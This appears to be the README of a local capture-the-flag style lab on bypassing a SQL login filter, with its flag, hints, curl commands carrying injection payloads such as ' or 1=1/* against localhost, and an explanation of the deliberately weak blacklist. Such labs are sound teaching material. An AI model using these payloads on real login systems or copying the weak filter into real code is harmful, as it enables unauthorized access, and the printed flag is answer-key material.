# SQLi Login Bypass — Medium

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express / sql.js
**Difficulty:** Medium — a naive blacklist filter is now in place

## Objective

Reach the admin dashboard. Your easy-tier payload (`admin'--`) will now be rejected — the app filters it. Find a way around the filter.

Flag: `FLAG{sqli_login_bypass_medium_ok}`

## How to Run

```bash
chmod +x run.sh
PORT=8002 ./run.sh   # defaults to 8002 already, override with PORT if needed
```

Visit: `http://localhost:8002/login`

## Tools to Use

- **Burp Suite** (Proxy + Repeater) — send the login request to Repeater, you'll be iterating on payloads quickly
- **curl** — once you've found the working payload shape

## Hints

1. Your easy-tier payload gets rejected now — something is stripping part of it. Check the server console (`[SQL EXECUTED]`) to see what your payload looks like *after* filtering.
2. The filter is looking for exact text. Filters that match exact casing or exact substrings are common — and commonly incomplete.
3. SQL has more than one way to comment out the rest of a line. `--` isn't the only option.
4. Try varying the case of your keywords, and try a different comment style than `--`.

## Curl Hints

```bash
# This will now fail (filtered):
curl -i -X POST http://localhost:8002/login -d "username=admin'--&password=x"

# Bypass shape — vary case, use a block comment instead of --
curl -i -c cookies.txt -X POST http://localhost:8002/login \
  --data-urlencode "username=' or 1=1/*" \
  --data-urlencode "password=x"

curl -b cookies.txt http://localhost:8002/dashboard
```

## What's Actually Happening (read after solving)

The filter does this:
```js
function weakFilter(input) {
  return input.replace(/OR/g, '').replace(/-\-/g, '');
}
```
It's case-sensitive and only knows about one comment style. `or` (lowercase) sails right through, and SQLite also supports `/* */` block comments, which the filter never checks for. Blacklisting specific strings almost never generalizes — this is why real-world fixes use parameterized queries, not input filtering.
